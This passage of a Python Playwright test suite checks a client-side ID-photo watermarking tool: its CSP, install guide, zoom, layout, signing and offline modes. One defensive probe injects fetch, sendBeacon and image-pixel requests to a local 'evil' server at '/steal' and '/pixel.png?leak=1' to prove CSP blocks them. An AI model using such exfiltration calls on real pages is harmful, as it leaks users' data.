    p.wait_for_selector("#clearedBox:not(.hidden)")
    left = p.evaluate("""() => ['purpose', 'recipient', 'file', 'keyFile', 'vFile', 'vKeyFile', 'askText']
        .filter(id => document.getElementById(id).value !== '')""")
    check("清除照片：用途、收件人、所有檔案選擇欄位都清空", left == [], str(left))
    check("清除照片：驗證畫面的結果也清掉", p.evaluate("document.getElementById('vInfo').childElementCount") == 0
          and not p.is_visible("#vOut"))
    c.close()


def hub_checks(b, site, base):
    """tools.alphacurve.io 首頁：沒有 JS、自己的 CSP、不跟工具頁的 CSP 混在一起。"""
    ctx = b.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    ctx.add_init_script(VIOLATION_HOOK)
    p = ctx.new_page()
    reqs, errs = [], []
    p.on("request", lambda q: reqs.append(q.url))
    p.on("console", lambda m: m.type == "error" and errs.append(m.text))
    p.on("pageerror", lambda e: errs.append(str(e)))
    r = p.goto(site)
    csp = r.headers.get("content-security-policy", "")
    check("首頁：CSP 標頭只有一條、沒有 script-src、frame-ancestors 'none'",
          csp.count("default-src") == 1 and "script-src" not in csp and "frame-ancestors 'none'" in csp
          and "connect-src 'none'" in csp, csp)
    check("首頁：沒有可執行的 <script>（只有 JSON-LD 結構化資料）",
          p.evaluate("[...document.scripts].every(s => s.type === 'application/ld+json')"))
    geo_checks(p, site, site, "首頁")
    check("首頁：列出證件照浮水印", "證件照浮水印" in p.inner_text(".tools"))
    check("首頁：頁尾有 IG 和公司名稱", "@ai.jamessh" in p.inner_text("footer") and "艾菲肯有限公司" in p.inner_text("footer"))
    icon_ok = p.evaluate("[...document.images].every(i => i.complete && i.naturalWidth > 0)")
    check("首頁：工具圖示載入成功", icon_ok)
    check("首頁：只抓自己（同源）", all(u.startswith(site) for u in reqs), str(reqs))
    check("首頁：沒有錯誤、沒有 CSP 違規", not errs and p.evaluate("window.__csp.length") == 0,
          f"{errs} {p.evaluate('window.__csp')}")
    overflow = p.evaluate("document.documentElement.scrollWidth > innerWidth")
    check("首頁：手機寬度沒有左右捲動", not overflow)
    p.screenshot(path=str(DOCS / "v8-hub.png"), full_page=True)
    with p.expect_navigation():
        p.click(".tool")
    check("首頁點工具 → 進入 /watermark/", p.url == base, p.url)
    r2 = p.goto(base)
    geo_checks(p, site, base, "工具頁")
    csp2 = r2.headers.get("content-security-policy", "")
    check("工具頁：CSP 標頭只有一條（沒跟首頁的合併）", csp2.count("default-src") == 1 and "script-src" in csp2, csp2)
    p.goto(site.rstrip("/") + "/watermark")
    check("/watermark 自動轉到 /watermark/", p.url == base, p.url)
    r3 = p.goto(site + "no-such-page")
    check("不存在的網址回 404 頁", r3.status == 404 and "找不到" in p.inner_text("h1"), str(r3.status))
    ctx.close()


def coach_checks(b, base):
    for key, ua in UAS.items():
        mobile = {"viewport": {"width": 390, "height": 844}, "device_scale_factor": 3, "is_mobile": True,
                  "has_touch": True, "user_agent": ua}
        if key == "ipad":
            mobile["viewport"] = {"width": 820, "height": 1180}
        c = b.new_context(**mobile)
        c.add_init_script(VIOLATION_HOOK)
        p = c.new_page()
        p.goto(base)
        if key == "ios26":
            step_nav_checks(p, tag="［ios26］")
        else:
            to_step4(p)
        p.click("#safe > summary")
        check(f"［{key}］「為什麼可以放心」裡：手機不顯示下載鈕，改顯示「只有電腦能用」",
              not p.is_visible("#selfDl") and p.is_visible("#selfDlMobile") and "只有電腦" in p.inner_text("#selfDlMobile"))
        p.click("#safe > summary")
        p.click("#installBtn")
        check(f"［{key}］按「安裝成 App」打開教學圖層", p.is_visible("#coach") and p.is_visible("#coachCard"))
        check(f"［{key}］頁面上沒有指位置的箭頭", p.locator("#coachArrow, .coach-arrow").count() == 0)
        if key == "ios26":
            p.screenshot(path=str(DOCS / "v5-ios26-step1.png"))
        if key == "ios-line":
            p.screenshot(path=str(DOCS / "v5-line.png"))
            href = p.get_attribute("#coachLine", "href")
            check("［LINE］有「用 Safari 開啟」按鈕，網址帶 openExternalBrowser=1",
                  p.is_visible("#coachLine") and href == "/watermark/?openExternalBrowser=1", str(href))
        if key == "android-ig":
            check("［IG］第一步有「複製網址」按鈕", p.is_visible("#coachCopy"))
            p.click("#coachCopy")
            check("［IG］按了會顯示已複製或網址", bool(wait_text(p, "#coachCopyNote", lambda t: bool(t), tries=30)))
        if key in ("android-chrome", "ios-chrome"):
            check(f"［{key}］不是 App 內瀏覽器時不顯示「複製網址」", not p.is_visible("#coachCopy"))
            p.screenshot(path=str(DOCS / f"v5-{key}-step1.png"))
        p.click("#coachHelp > summary")
        help_txt = p.inner_text("#coachHelp")
        check(f"［{key}］「找不到？」展開後列出各瀏覽器做法",
              all(w in help_txt for w in ["iPhone Safari", "iPhone Chrome", "英文介面", "Add to Home Screen", "Android Chrome", "Samsung", "複製網址"]))
        if key == "ios-chrome":
            p.screenshot(path=str(DOCS / "v5-help.png"))
        p.click("#coachHelp > summary")
        steps = coach_steps(p)
        if key == "ios26":
            p.screenshot(path=str(DOCS / "v5-ios26-last.png"))
        texts = " / ".join(t for t, _ in steps)
        expect = {
            "ios26": (3, 3, ["⋯", "≡", "分享", "顯示更多", "View More", "加入主畫面", "以網頁 App 打開", "Open as Web App"]),
            "ios18": (3, 3, ["分享", "加入主畫面", "加入"]),
            "ipad": (3, 3, ["分享", "加入主畫面"]),
            "ios-chrome": (3, 3, ["分享", "⋯", "顯示更多", "加入主畫面", "Add to Home Screen"]),
            "ios-line": (2, 1, ["LINE", "安裝成 App"]),
            "android-chrome": (3, 2, ["⋮", "≡", "安裝應用程式", "加到主畫面"]),
            "samsung": (3, 2, ["≡", "新增頁面至", "主畫面"]),
            "android-ig": (4, 1, ["Instagram", "⋯", "⋮", "用瀏覽器開啟", "安裝成 App"]),
        }[key]
        check(f"［{key}］步驟數、第一步圖示數、內容正確",
              len(steps) == expect[0] and steps[0][1] == expect[1] and all(w in texts for w in expect[2]),
              f"{len(steps)} {[n for _, n in steps]} {texts}")
        bad = [w for w in ["右上", "右下", "左上", "左下", "最下面中間", "網址列右邊"] if w in texts]
        check(f"［{key}］步驟文字不寫固定位置（各瀏覽器位置不同）", not bad, str(bad))
        check(f"［{key}］最後一步按「知道了」關閉、恢復捲動",
              (p.click("#coachNext") or True) and not p.is_visible("#coach")
              and "coach-open" not in (p.get_attribute("body", "class") or ""))
        p.click("#installBtn")
        p.keyboard.press("Escape")
        esc_ok = not p.is_visible("#coach")
        p.click("#installBtn")
        p.mouse.click(5, 420)            # 點卡片外面
        check(f"［{key}］Esc、點外面都能關掉", esc_ok and not p.is_visible("#coach"))
        check(f"［{key}］沒有 CSP 違規", p.evaluate("window.__csp") == [], str(p.evaluate("window.__csp")))
        c.close()

    # 電腦：顯示「下載整個工具」，沒有安裝 API 時顯示文字說明、不跳圖層
    c = b.new_context(viewport={"width": 1280, "height": 900})
    p = c.new_page()
    p.goto(base)
    check("［電腦］一開始看不到下載鈕（收在「為什麼可以放心」裡）", not p.is_visible("#selfDl"))
    p.click("#safe > summary")
    check("［電腦］展開後顯示「下載整個工具（電腦版）」、指向自己",
          p.is_visible("#selfDl") and p.get_attribute("#selfDl", "href") == "/watermark/" and not p.is_visible("#selfDlMobile"))
    p.locator("#selfDlBox").scroll_into_view_if_needed()
    p.screenshot(path=str(DOCS / "v4-desktop-download.png"))
    to_step4(p)
    p.click("#installBtn")
    check("［電腦］沒有安裝 API 時顯示文字說明、不開教學圖層",
          not p.is_visible("#coach") and p.is_visible("#installTip"))
    c.close()


def zoom_checks(b, base):
    """點照片放大檢視：第 2、4 步可以，第 3 步（畫遮罩）不行；關掉就釋放 blob；沒有對外連線。"""
    c = b.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=2, is_mobile=True, has_touch=True)
    c.add_init_script(VIOLATION_HOOK)
    p = c.new_page()
    reqs = []
    p.goto(base)
    p.on("request", lambda r: reqs.append(r.url))
    p.set_input_files("#file", str(FAKE))
    p.wait_for_selector("#stage:not(.hidden)")
    p.click("#to2")
    p.fill("#purpose", "租屋")
    check("［放大］步驟 2 照片上有「放大看」按鈕", p.is_visible("#zoomBadge"))
    p.click("#canvas")
    p.wait_for_selector("#zoom:not(.hidden)")
    p.wait_for_function("document.getElementById('zoomImg').naturalWidth > 0")
    src = p.get_attribute("#zoomImg", "src") or ""
    nat = p.eval_on_selector("#zoomImg", "e => [e.naturalWidth, e.naturalHeight]")
    cw = p.eval_on_selector("#canvas", "e => [e.width, e.height]")
    check("［放大］點照片打開全螢幕檢視，用本機 blob、原始解析度", src.startswith("blob:") and nat == cw, f"{src[:12]} {nat} {cw}")
    p.screenshot(path=str(DOCS / "v7-zoom-fit.png"))
    w0 = p.eval_on_selector("#zoomImg", "e => e.getBoundingClientRect().width")
    p.click("#zoomIn"); p.click("#zoomIn")
    w1 = p.eval_on_selector("#zoomImg", "e => e.getBoundingClientRect().width")
    check("［放大］按＋會放大", w1 > w0 * 2.4, f"{w0:.0f}→{w1:.0f}")
    p.screenshot(path=str(DOCS / "v7-zoom-in.png"))
    p.click("#zoomOut"); p.click("#zoomOut"); p.click("#zoomOut")
    w2 = p.eval_on_selector("#zoomImg", "e => e.getBoundingClientRect().width")
    check("［放大］按−最小回到全圖", abs(w2 - w0) < 1, f"{w2:.0f}/{w0:.0f}")
    p.click("#zoomClose")
    check("［放大］關閉後釋放圖片", not p.is_visible("#zoom") and p.get_attribute("#zoomImg", "src") is None
          and "zoom-open" not in (p.get_attribute("body", "class") or ""))
    p.click("#zoomBadge")
    p.wait_for_selector("#zoom:not(.hidden)")
    p.keyboard.press("Escape")
    check("［放大］「放大看」按鈕也能打開、Esc 關閉", not p.is_visible("#zoom"))
    p.click("#to3")
    p.wait_for_selector("#step3:not(.hidden)")
    p.click("#canvas")
    p.wait_for_timeout(200)
    check("［放大］步驟 3 點照片不會放大（是畫遮罩）", not p.is_visible("#zoom") and not p.is_visible("#zoomBadge"))
    ta = p.eval_on_selector("#canvas", "e => getComputedStyle(e).touchAction")
    check("［遮資料］兩指縮放交給瀏覽器（touch-action: pinch-zoom）", ta == "pinch-zoom", ta)
    before = p.inner_text("#maskCount")
    p.evaluate("""() => {
      const c = document.getElementById('canvas'), r = c.getBoundingClientRect();
      const ev = (type, id, x, y) => c.dispatchEvent(new PointerEvent(type, {pointerId: id, pointerType: 'touch',
        isPrimary: id === 11, clientX: r.left + x, clientY: r.top + y, bubbles: true, cancelable: true}));
      // 兩指捏合：第一指先動，第二指放下後一起移動、放開
      ev('pointerdown', 11, 40, 40); ev('pointermove', 11, 120, 120);
      ev('pointerdown', 12, 200, 150); ev('pointermove', 11, 60, 60); ev('pointermove', 12, 240, 180);
      ev('pointerup', 11, 60, 60); ev('pointerup', 12, 240, 180);
      // 瀏覽器接手手勢（pointercancel）
      ev('pointerdown', 13, 40, 40); ev('pointermove', 13, 150, 150); ev('pointercancel', 13, 150, 150);
    }""")
    check("［遮資料］兩指縮放、瀏覽器接手時不會多出遮罩", p.inner_text("#maskCount") == before, p.inner_text("#maskCount"))
    p.evaluate("""() => {
      const c = document.getElementById('canvas'), r = c.getBoundingClientRect();
      const ev = (type, x, y) => c.dispatchEvent(new PointerEvent(type, {pointerId: 21, pointerType: 'touch',
        isPrimary: true, clientX: r.left + x, clientY: r.top + y, bubbles: true, cancelable: true}));
      ev('pointerdown', 30, 30); ev('pointermove', 150, 120); ev('pointerup', 150, 120);
    }""")
    check("［遮資料］之後一指照樣能畫遮罩", int(p.inner_text("#maskCount")) == int(before) + 1, p.inner_text("#maskCount"))
    p.click("#steps button[data-step='4']")
    p.click("#canvas")
    p.wait_for_selector("#zoom:not(.hidden)")
    check("［放大］步驟 4 也能放大檢查", p.is_visible("#zoomImg"))
    p.click("#zoomClose")
    ext = [r for r in reqs if not r.startswith(("blob:", "data:"))]
    check("［放大］整個過程沒有對外連線", ext == [], str(ext))
    check("［放大］沒有 CSP 違規", p.evaluate("window.__csp") == [], str(p.evaluate("window.__csp")))
    c.close()


def safe_section_checks(b, base):
    c = b.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    p = c.new_page()
    p.goto(base)
    check("頁面上不再直接顯示 GitHub 連結和「驗證一張照片」",
          not p.is_visible("a[href*='github.com']") and not p.is_visible("#verifyLink"))
    p.click("#safe > summary")
    items = p.locator("#safe > ul > li")
    check("「為什麼可以放心」第 5 點是「驗證一張照片」",
          items.count() == 6 and "驗證一張照片" in items.nth(4).inner_text() and p.is_visible("#verifyLink"))
    ai_button_checks(p, items.nth(5))
    p.click("#verify > summary")
    m4 = p.inner_text("#verify")
    check("GitHub 原始碼放在「方法四：看原始碼」裡",
          "方法四" in m4 and p.is_visible("#verify a[href='https://github.com/JamesShieh0510/id-watermark']")
          and m4.index("GitHub") > m4.index("方法四"))
    c.close()

    # 「為什麼？」：收合時按下要先展開再捲過去
    def why_ok(p):
        p.wait_for_timeout(900)   # 等平滑捲動結束
        return p.evaluate("""() => { const s = document.getElementById('safe');
          const r = s.getBoundingClientRect();
          return s.open && !s.classList.contains('hidden') && r.top >= -2 && r.top < innerHeight * 0.5; }""")
    c = b.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True)
    p = c.new_page()
    p.goto(base)
    check("「為什麼？」：一開始「為什麼可以放心」是收合的", not p.evaluate("document.getElementById('safe').open"))
    p.click(".trust .why")
    check("「為什麼？」第 1 步：展開並捲到「為什麼可以放心」", why_ok(p))
    check("「為什麼？」網址不加 #safe", "#" not in p.url, p.url)
    p.click("#verifyLink")
    p.evaluate("scrollTo(0, 0)")
    p.click(".trust .why")
    check("「為什麼？」驗證畫面：離開驗證畫面並展開", why_ok(p) and not p.evaluate("document.body.classList.contains('vmode')"))
    c.close()


def step2_layout_checks(b, base):
    """直式大照片：步驟 2 的預覽不能把輸入框擠掉；鍵盤打開（可見高度變小）時輸入框要看得到。"""
    tall = pathlib.Path(tempfile.mkdtemp()) / "tall.jpg"
    Image.open(FAKE).rotate(90, expand=True).resize((1500, 2600)).save(tall, quality=85)
    for w, h, tag in [(390, 844, "iPhone 一般"), (375, 667, "iPhone SE")]:
        c = b.new_context(viewport={"width": w, "height": h}, device_scale_factor=2, is_mobile=True, has_touch=True)
        c.add_init_script(VIOLATION_HOOK)
        p = c.new_page()
        p.goto(base)
        p.set_input_files("#file", str(tall))
        p.wait_for_selector("#stage:not(.hidden)")
        p.click("#to2")
        p.wait_for_selector("#step2:not(.hidden)")
        p.wait_for_timeout(200)
        stage_h = p.eval_on_selector("#stage", "e => e.getBoundingClientRect().height")
        inp = p.eval_on_selector("#purpose", "e => { const r = e.getBoundingClientRect(); return [r.top, r.bottom]; }")
        check(f"［{tag}］直式照片：步驟 2 預覽不超過畫面 40%", stage_h <= h * 0.4, f"{stage_h:.0f}/{h}")
        check(f"［{tag}］直式照片：不用捲動就看得到輸入框", inp[1] <= h, str(inp))
        check(f"［{tag}］步驟 2 不顯示「為什麼可以放心」", not p.is_visible("#safe"))
        if tag == "iPhone 一般":
            p.screenshot(path=str(DOCS / "v6-step2-tall.png"))
        # 模擬鍵盤：可見高度剩 400px
        p.set_viewport_size({"width": w, "height": 400})
        p.focus("#purpose")
        p.keyboard.type("租屋")
        p.wait_for_timeout(500)
        stage_h = p.eval_on_selector("#stage", "e => e.getBoundingClientRect().height")
        inp = p.eval_on_selector("#purpose", "e => { const r = e.getBoundingClientRect(); return [r.top, r.bottom]; }")
        prev = p.eval_on_selector("#wmPreview", "e => e.getBoundingClientRect().bottom")
        check(f"［{tag}］鍵盤打開：預覽縮小（≤ 可見高度 30%）", stage_h <= 400 * 0.3, f"{stage_h:.0f}")
        check(f"［{tag}］鍵盤打開：輸入框在預覽下面、完整看得到", inp[0] >= stage_h - 1 and inp[1] <= 400, f"{inp} stage={stage_h:.0f}")
        check(f"［{tag}］鍵盤打開：浮水印文字預覽也看得到", prev <= 400, f"{prev:.0f}")
        if tag == "iPhone 一般":
            p.screenshot(path=str(DOCS / "v6-step2-keyboard.png"))
        p.click("#step2 h2")
        p.wait_for_timeout(200)
        check(f"［{tag}］收起鍵盤後恢復正常大小", "typing" not in (p.get_attribute("body", "class") or ""))
        p.set_viewport_size({"width": w, "height": h})
        p.click("#to3")
        p.wait_for_selector("#step3:not(.hidden)")
        check(f"［{tag}］步驟 3 不顯示「為什麼可以放心」", not p.is_visible("#safe"))
        p.click("#steps button[data-step='4']")
        p.wait_for_selector("#step4:not(.hidden)")
        check(f"［{tag}］步驟 4 不顯示「為什麼可以放心」", not p.is_visible("#safe"))
        p.click("#steps button[data-step='5']")
        p.wait_for_selector("#step5:not(.hidden)")
        check(f"［{tag}］最後一步（步驟 5）顯示「為什麼可以放心」", p.is_visible("#safe"))
        p.click("#steps button[data-step='1']")
        check(f"［{tag}］回到步驟 1 也顯示「為什麼可以放心」", p.is_visible("#safe"))
        check(f"［{tag}］沒有 CSP 違規", p.evaluate("window.__csp") == [], str(p.evaluate("window.__csp")))
        c.close()


def main():
    tmp = pathlib.Path(tempfile.mkdtemp())
    fake = tmp / "fake_id.jpg"
    subprocess.run([sys.executable, str(ROOT / "tests" / "make_fake_id.py"), str(fake)], check=True)
    global FAKE
    FAKE = fake
    Image.open(fake).save(DOCS / "test-input-fake-id.jpg", quality=85)

    r = subprocess.run([sys.executable, str(ROOT / "tools" / "update_csp.py"), "--check"])
    check("CSP hash 與內嵌程式一致", r.returncode == 0)
    hdr = (ROOT / "public" / "_headers").read_text(encoding="utf-8")
    html = (ROOT / "public" / "watermark" / "index.html").read_text(encoding="utf-8")
    for name, text in (("_headers", hdr), ("<meta>", html)):
        check(f"{name} CSP 仍是 connect-src 'none'、worker-src 'none'",
              "connect-src 'none'" in text and "worker-src 'none'" in text and "unsafe-" not in text)
    check("沒有外部程式／CDN", not re.search(r"<script[^>]+src=|<link[^>]+stylesheet", html))
    tool_csp = [l for l in hdr.split("/watermark/*", 1)[1].splitlines() if "Content-Security-Policy" in l][0]
    check("工具頁 CSP 的圖片只允許同網域與本機資料（img-src 'self' blob: data:）",
          "img-src 'self' blob: data:;" in tool_csp and "img-src 'self' blob: data:;" in html)
    check("說明沒有「所有對外連線」這種過度的說法", "所有對外連線" not in html)

    port = free_port()
    server = subprocess.Popen([sys.executable, str(ROOT / "tools" / "serve.py"), str(port)],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    site = f"http://127.0.0.1:{port}/"
    base = site + "watermark/"
    for _ in range(50):
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
            break
        except OSError:
            time.sleep(0.1)
    try:
        with sync_playwright() as pw:
            browser = launch(pw)
            ctx = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=3,
                                      is_mobile=True, has_touch=True, accept_downloads=True,
                                      locale="zh-TW")
            ctx.add_init_script(VIOLATION_HOOK)
            page = ctx.new_page()
            reqs, console_err = [], []
            page.on("request", lambda q: reqs.append(q.url))
            page.on("console", lambda m: m.type == "error" and console_err.append(m.text))
            page.on("pageerror", lambda e: console_err.append(str(e)))

            resp = page.goto(base)
            csp = resp.headers.get("content-security-policy", "")
            check("伺服器回應帶 CSP 標頭", "connect-src 'none'" in csp and "frame-ancestors 'none'" in csp)
            page.wait_for_load_state("load")
            page.screenshot(path=str(DOCS / "mobile-390x844.png"))
            page.screenshot(path=str(DOCS / "v3-home.png"))
            page.screenshot(path=str(DOCS / "mobile-full-page.png"), full_page=True)
            loaded = list(reqs)

            # ---- 離線跑完整流程 ----
            ctx.set_offline(True)
            page.wait_for_timeout(200)
            check("離線時頁面顯示離線狀態", "離線" in page.inner_text("#netText"))
            cdp = ctx.new_cdp_session(page)
            out = DOCS / "result-sample.jpg"
            run_flow(page, fake, out, cdp=cdp, shots=True)
            verify_output(out, fake)

            # ---- 數位簽章（一樣離線） ----
            clear_photo(page)
            signed = DOCS / "result-signed-sample.jpg"
            run_flow(page, fake, signed, cdp=cdp, sign=True, tag="［簽章］")
            page.evaluate("document.getElementById('step4').scrollIntoView({block: 'start'})")
            page.wait_for_timeout(100)
            page.screenshot(path=str(DOCS / "v3-finish.png"))
            page.click("#back3")
            page.click("#back2")
            page.click("#keyDl")
            check("下載金鑰檔前先跳出警告（像印章、沒有加密）",
                  page.is_visible("#keyWarn") and "印章" in page.inner_text("#keyWarn") and "沒有加密" in page.inner_text("#keyWarn"))
            with page.expect_download() as dl:
                page.click("#keyDlOk")
            key_file = tmp / "key.json"
            dl.value.save_as(str(key_file))
            kj = json.loads(key_file.read_text(encoding="utf-8"))
            check("金鑰檔是 JWK（含私鑰）且附指紋",
                  kj.get("format") == "id-watermark-key" and "d" in kj.get("jwk", {}) and re.fullmatch(FP_RE, kj["fingerprint"]),
                  kj.get("alg", ""))
            if shutil.which("zbarimg"):
                z = subprocess.run(["zbarimg", "-q", "--raw", str(signed)], capture_output=True, text=True).stdout
                check("一般 QR 掃描器（zbar）讀得出簽章 QR", z.startswith("IDWM1 ") and "\n租屋\n" in z, z[:20])
            signed_checks(page, signed, tmp, tag="［簽章］", shots=True, key_file=key_file)
            st = page.evaluate("""async () => localStorage.length + sessionStorage.length +
                (indexedDB.databases ? (await indexedDB.databases()).length : 0)""")
            check("瀏覽器儲存空間完全沒用到", st == 0, str(st))

            during = [u for u in reqs[len(loaded):] if not u.startswith(("blob:", "data:"))]
            check("處理照片、簽章、驗證過程中零網路請求", during == [], str(during))
            check("頁面載入只抓自己（同源）", all(u.startswith(base) for u in loaded), str(loaded))
            print("   載入時的請求：", loaded)

            # ---- 清除 ----
            clear_photo(page)
            w = page.evaluate("document.getElementById('canvas').width")
            check("清除後畫布歸零、停在第 5 步（顯示已清除）",
                  w == 0 and page.is_visible("#step5") and page.is_visible("#clearedNote") and not page.is_visible("#stage"))
            ctx.set_offline(False)

            # ---- CSP 是否真的擋得住（在線上狀態測，證明是 CSP 不是斷網） ----
            check("正常使用過程沒有 console 錯誤", not console_err, str(console_err))
            v0 = page.evaluate("window.__csp")
            check("正常使用過程沒有任何 CSP 違規", v0 == [], str(v0))
            page.evaluate("window.__csp = []")
            evil, hits = attacker_server()
            evil_url = f"http://localhost:{evil.server_address[1]}"
            probes = page.evaluate("""async (evil) => {
              const out = {};
              try { await fetch(evil + '/steal', {method:'POST', body:'x'}); out.fetchExt = 'sent'; }
              catch (e) { out.fetchExt = 'blocked'; }
              try { await fetch('/'); out.fetchSelf = 'sent'; } catch (e) { out.fetchSelf = 'blocked'; }
              try { navigator.sendBeacon(evil + '/beacon', 'x'); } catch (e) {}
              await new Promise(r => { const i = new Image(); i.onload = i.onerror = r; i.src = evil + '/pixel.png?leak=1'; });
              await new Promise(r => setTimeout(r, 800));
              return out;
            }""", evil_url)
            viol = sorted(set(page.evaluate("window.__csp")))
            check("CSP 擋下 fetch（外部與同源）", probes["fetchExt"] == "blocked" and probes["fetchSelf"] == "blocked",
                  str(probes))
            check("外部伺服器收到 0 個請求（fetch / beacon / 圖片都被擋）", hits == [],
                  f"hits={hits} violations={viol}")
            evil.shutdown()
            check("手機上不顯示「下載整個工具」", not page.is_visible("#selfDl"))
            ctx.close()

            # ---- PWA ----
            pwa_checks(pw, base, tmp)

            # ---- 首頁（工具目錄）、404、網址轉向 ----
            hub_checks(browser, site, base)

            # ---- 不支援 Ed25519 的瀏覽器：改用 ECDSA P-256 ----
            cx = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True,
                                     accept_downloads=True)
            cx.add_init_script("""
              for (const fn of ['generateKey', 'importKey', 'sign', 'verify']) {
                const orig = SubtleCrypto.prototype[fn];
                SubtleCrypto.prototype[fn] = function (...a) {
                  const alg = fn === 'importKey' ? a[2] : a[0];
                  if (alg && (alg === 'Ed25519' || alg.name === 'Ed25519'))
                    return Promise.reject(new DOMException('no', 'NotSupportedError'));
                  return orig.apply(this, a);
                };
              }""")
            px = cx.new_page()
            px.goto(base)
            cx.set_offline(True)
            pecdsa = tmp / "ecdsa.jpg"
            run_flow(px, fake, pecdsa, cdp=cx.new_cdp_session(px), sign=True, tag="［P-256］")
            check("［P-256］介面說明改用 ECDSA P-256", "P-256" in px.inner_text("#checklist")
                  and not px.locator("#sigAlgNote").evaluate("e => e.classList.contains('hidden')"))
            signed_checks(px, pecdsa, tmp, tag="［P-256］")
            cx.close()

            # ---- file:// 單檔離線 ----
            ctx2 = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True,
                                       accept_downloads=True, offline=True)
            ctx2.add_init_script(VIOLATION_HOOK)
            p2 = ctx2.new_page()
            errs2 = []
            p2.on("pageerror", lambda e: errs2.append(str(e)))
            # 模擬「下載整個工具」：只把那一個 HTML 放到別的資料夾
            single = tmp / "offline" / "證件照浮水印.html"
            single.parent.mkdir()
            shutil.copy(ROOT / "public" / "watermark" / "index.html", single)
            p2.goto(single.as_uri())
            check("file:// 顯示「離線版」、不顯示下載鈕", p2.is_visible("#offlineNote") and not p2.is_visible("#selfDl"))
            cdp2 = ctx2.new_cdp_session(p2)
            run_flow(p2, fake, tmp / "file_result.jpg", cdp=cdp2, tag="［file://］")
            clear_photo(p2)
            fsigned = tmp / "file_signed.jpg"
            run_flow(p2, fake, fsigned, cdp=cdp2, sign=True, tag="［file:// 簽章］")
            signed_checks(p2, fsigned, tmp, tag="［file://］")
            check("file:// 離線開單一 HTML 可用、無 CSP 違規",
                  not errs2 and p2.evaluate("window.__csp.length") == 0,
                  f"errs={errs2} csp={p2.evaluate('window.__csp')}")
            ctx2.close()
            browser.close()
    finally:
        server.terminate()

    failed = [n for n, ok in results if not ok]
    print(f"\n{len(results) - len(failed)}/{len(results)} 通過")
    if failed:
        print("失敗：", failed)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
